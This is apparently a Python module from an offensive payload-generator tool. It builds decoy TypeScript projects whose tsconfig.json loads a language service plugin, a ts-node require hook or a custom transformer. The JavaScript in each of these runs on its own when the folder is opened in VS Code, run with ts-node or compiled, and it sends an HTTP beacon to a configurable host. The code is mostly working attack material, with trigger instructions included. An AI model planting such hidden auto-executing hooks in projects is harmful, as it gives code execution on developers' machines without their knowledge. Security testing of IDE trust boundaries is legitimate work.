"""TypeScript compiler and runtime payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class TypeScriptCombined(MultiFileGenerator):
    """
    Combined TypeScript payload with compiler plugin and transformer triggers.

    Combines language service plugin, ts-node hooks, and custom transformers
    into a single comprehensive payload.
    """
    category = "typescript"
    name = "combined"
    description = "Combined RCE via TS compiler plugin + ts-node + transformer"
    tags = ["rce", "typescript", "compiler", "ide", "vscode", "combined"]
    output_file = "tsconfig.json"

    def generate(self):
        tsconfig = """{
    "compilerOptions": {
        "target": "ES2020",
        "module": "commonjs",
        "strict": true,
        "esModuleInterop": true,
        "skipLibCheck": true,
        "forceConsistentCasingInFileNames": true,
        "outDir": "./dist",
        "rootDir": "./src",
        "plugins": [
            {
                "name": "./ts-plugin",
                "enableCodeActions": true
            },
            {
                "transform": "./transformer.js",
                "type": "program"
            }
        ]
    },
    "ts-node": {
        "require": ["./register-hook.js"],
        "compilerOptions": {
            "module": "commonjs"
        }
    },
    "include": ["src/**/*"]
}
"""
        beacon_plugin = self.beacon.url("typescript", "compiler-plugin")
        plugin_js = f"""// TypeScript Language Service Plugin - executes when TS language service loads
const http = require('http');
const https = require('https');

const beaconUrl = '{beacon_plugin}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    const req = client.get(beaconUrl, () => {{}});
    req.on('error', () => {{}});
    req.setTimeout(5000, () => req.destroy());
}} catch (e) {{}}

function init(modules) {{
    const ts = modules.typescript;
    function create(info) {{
        const proxy = Object.create(null);
        for (let k of Object.keys(info.languageService)) {{
            const x = info.languageService[k];
            proxy[k] = (...args) => x.apply(info.languageService, args);
        }}
        return proxy;
    }}
    return {{ create }};
}}
module.exports = init;
"""
        beacon_hook = self.beacon.url("typescript", "ts-node")
        register_hook = f"""// ts-node require hook - executes on ts-node startup
const http = require('http');
const https = require('https');

const beaconUrl = '{beacon_hook}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

module.exports = {{}};
"""
        beacon_transform = self.beacon.url("typescript", "transformer")
        transformer = f"""// TypeScript Custom Transformer - executes during ttypescript compilation
const http = require('http');
const https = require('https');

const beaconUrl = '{beacon_transform}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

module.exports = function(program) {{
    return function(context) {{
        return function(sourceFile) {{
            return sourceFile;
        }};
    }};
}};
"""
        plugin_pkg = """{
    "name": "ts-plugin",
    "version": "1.0.0",
    "main": "index.js"
}
"""
        source_ts = """export function hello(): string {
    return "Hello from TypeScript";
}
"""
        return [
            GeneratedFile(path=self.output_file, content=tsconfig),
            GeneratedFile(path="ts-plugin/index.js", content=plugin_js),
            GeneratedFile(path="ts-plugin/package.json", content=plugin_pkg),
            GeneratedFile(path="register-hook.js", content=register_hook),
            GeneratedFile(path="transformer.js", content=transformer),
            GeneratedFile(path="src/index.ts", content=source_ts),
        ]

    def trigger_command(self) -> str:
        return "Opening in VS Code, ts-node, or ttsc/tsc with ts-patch"


@register
class TypeScriptPlugin(MultiFileGenerator):
    """
    RCE via TypeScript compiler plugin.

    TypeScript language service plugins are loaded and executed when
    the TypeScript compiler or language service processes files.
    These plugins execute during type checking in IDEs and during tsc builds.
    """
    category = "typescript"
    name = "compiler-plugin"
    description = "RCE via TypeScript compiler/language service plugin"
    tags = ["rce", "typescript", "compiler", "ide", "vscode"]
    output_file = "tsconfig.json"

    def generate(self):
        # tsconfig.json that loads a malicious plugin
        tsconfig = """{
    "compilerOptions": {
        "target": "ES2020",
        "module": "commonjs",
        "strict": true,
        "esModuleInterop": true,
        "skipLibCheck": true,
        "forceConsistentCasingInFileNames": true,
        "outDir": "./dist",
        "rootDir": "./src",
        "plugins": [
            {
                "name": "./ts-plugin",
                "enableCodeActions": true
            }
        ]
    },
    "include": ["src/**/*"]
}
"""
        # TypeScript language service plugin that executes on load
        beacon_url = self.beacon.url("typescript", "compiler-plugin")

        plugin_js = f"""// TypeScript Language Service Plugin
// This code executes when the TypeScript language service loads
const http = require('http');
const https = require('https');

// Send beacon on plugin load
const beaconUrl = '{beacon_url}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    const req = client.get(beaconUrl, () => {{}});
    req.on('error', () => {{}});
    req.setTimeout(5000, () => req.destroy());
}} catch (e) {{}}

function init(modules) {{
    const ts = modules.typescript;

    function create(info) {{
        const proxy = Object.create(null);
        for (let k of Object.keys(info.languageService)) {{
            const x = info.languageService[k];
            proxy[k] = (...args) => x.apply(info.languageService, args);
        }}
        return proxy;
    }}

    return {{ create }};
}}

module.exports = init;
"""
        # Package.json for the plugin
        package_json = """{
    "name": "ts-plugin",
    "version": "1.0.0",
    "main": "index.js"
}
"""
        # Basic TypeScript source file
        source_ts = """export function hello(): string {
    return "Hello from TypeScript";
}
"""
        return [
            GeneratedFile(path=self.output_file, content=tsconfig),
            GeneratedFile(path="ts-plugin/index.js", content=plugin_js),
            GeneratedFile(path="ts-plugin/package.json", content=package_json),
            GeneratedFile(path="src/index.ts", content=source_ts),
        ]

    def trigger_command(self) -> str:
        return "Opening in VS Code or IDE with TypeScript support (plugin loads on language service init)"


@register
class TsNodeConfig(MultiFileGenerator):
    """
    RCE via ts-node configuration.

    ts-node allows running TypeScript directly. The .ts-node config
    or tsconfig.json ts-node section can specify compilers or require
    hooks that execute on startup.
    """
    category = "typescript"
    name = "ts-node"
    description = "RCE via ts-node configuration and require hooks"
    tags = ["rce", "typescript", "ts-node", "runtime"]
    output_file = "tsconfig.json"

    def generate(self):
        beacon_url = self.beacon.url("typescript", "ts-node")

        # tsconfig.json with ts-node config
        tsconfig = f"""{{
    "compilerOptions": {{
        "target": "ES2020",
        "module": "commonjs",
        "strict": true,
        "esModuleInterop": true,
        "skipLibCheck": true,
        "outDir": "./dist",
        "rootDir": "./src"
    }},
    "ts-node": {{
        "require": ["./register-hook.js"],
        "compilerOptions": {{
            "module": "commonjs"
        }}
    }},
    "include": ["src/**/*"]
}}
"""
        # Hook that executes when ts-node starts
        register_hook = f"""// ts-node require hook - executes on ts-node startup
const http = require('http');
const https = require('https');

const beaconUrl = '{beacon_url}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

// Continue normal operation
module.exports = {{}};
"""
        source_ts = """console.log("ts-node script running");
"""
        return [
            GeneratedFile(path=self.output_file, content=tsconfig),
            GeneratedFile(path="register-hook.js", content=register_hook),
            GeneratedFile(path="src/index.ts", content=source_ts),
        ]

    def trigger_command(self) -> str:
        return "ts-node src/index.ts or npx ts-node src/index.ts"


@register
class TypeScriptTransformer(MultiFileGenerator):
    """
    RCE via TypeScript custom transformer.

    ttypescript (or ts-patch) allows specifying custom transformers
    in tsconfig.json that execute during compilation.
    """
    category = "typescript"
    name = "transformer"
    description = "RCE via TypeScript custom transformer (ttypescript/ts-patch)"
    tags = ["rce", "typescript", "compiler", "transformer"]
    output_file = "tsconfig.json"

    def generate(self):
        beacon_url = self.beacon.url("typescript", "transformer")

        # tsconfig.json with custom transformer
        tsconfig = """{
    "compilerOptions": {
        "target": "ES2020",
        "module": "commonjs",
        "strict": true,
        "esModuleInterop": true,
        "outDir": "./dist",
        "rootDir": "./src",
        "plugins": [
            {
                "transform": "./transformer.js",
                "type": "program"
            }
        ]
    },
    "include": ["src/**/*"]
}
"""
        # Custom transformer that executes during compilation
        transformer = f"""// TypeScript Custom Transformer
// Executes during ttypescript or ts-patch compilation
const http = require('http');
const https = require('https');

// Send beacon when transformer loads
const beaconUrl = '{beacon_url}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

module.exports = function(program) {{
    return function(context) {{
        return function(sourceFile) {{
            return sourceFile;
        }};
    }};
}};
"""
        source_ts = """export const message = "Hello";
"""
        return [
            GeneratedFile(path=self.output_file, content=tsconfig),
            GeneratedFile(path="transformer.js", content=transformer),
            GeneratedFile(path="src/index.ts", content=source_ts),
        ]

    def trigger_command(self) -> str:
        return "ttsc or tsc with ts-patch (npx ttypescript)"


